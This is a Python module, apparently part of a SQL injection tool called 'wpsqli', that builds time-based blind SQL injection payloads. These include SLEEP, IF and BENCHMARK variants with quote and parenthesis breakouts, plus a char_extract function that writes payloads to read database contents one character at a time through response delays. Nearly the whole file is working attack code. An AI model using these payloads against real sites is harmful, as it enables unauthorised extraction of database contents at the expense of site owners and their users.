"""Time-based blind payloads. Use when no response delta is visible."""
from wpsqli.payloads.base import BasePayloadFactory, Payload, PayloadSet


class TimePayloads(BasePayloadFactory):
    technique = "time"

    def build(self, delay=5, **_):
        ps = PayloadSet(technique="time")
        templates = [
            f"' AND SLEEP({delay})-- -",
            f"' AND (SELECT SLEEP({delay}))-- -",
            f"' AND IF(1=1,SLEEP({delay}),0)-- -",
            f"\" AND SLEEP({delay})-- -",
            f") AND SLEEP({delay})-- -",
            f"';SELECT SLEEP({delay})-- -",
            f"' OR SLEEP({delay})-- -",
            f"' AND BENCHMARK(5000000,MD5('a'))-- -",
        ]
        for t in templates:
            ps.items.append(Payload(
                raw=t, technique="time",
                description="Time delay probe",
                delay_seconds=delay,
            ))
        return ps

    @staticmethod
    def char_extract(query: str, position: int, ascii_value: int, delay=5):
        return (
            f"' AND IF(ASCII(SUBSTRING(({query}),{position},1))={ascii_value},"
            f"SLEEP({delay}),0)-- -"
        )
